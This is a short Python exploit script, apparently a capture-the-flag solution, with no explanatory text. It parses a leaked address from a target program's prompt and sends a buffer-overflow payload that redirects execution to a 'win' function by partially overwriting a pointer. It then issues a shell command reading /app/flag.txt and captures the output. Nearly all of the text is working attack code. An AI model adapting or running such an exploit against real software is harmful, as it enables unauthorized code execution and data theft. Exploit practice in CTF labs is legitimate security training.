import os, sys, struct, time, select
WIN = 0x4011b6
def rd_until(tok):
    b = b''
    while tok not in b:
        c = os.read(0, 4096)
        if not c: break
        b += c
    return b
def w(x): os.write(1, x)
b = rd_until(b'> ')
a = int(b.split(b'`: ')[1].split(b'\n')[0], 16)
w(b'A'*8 + struct.pack('<Q', WIN) + b'B'*48 + struct.pack('<H', (a-0x50) & 0xffff))
time.sleep(0.5)
w(b'cat /app/flag.txt; echo; exit\n')
out = b''
t = time.time()
while time.time()-t < 5:
    r,_,_ = select.select([0],[],[],1)
    if r:
        c = os.read(0, 4096)
        if not c: break
        out += c
sys.stderr.write(out.decode(errors='replace')+'\n')
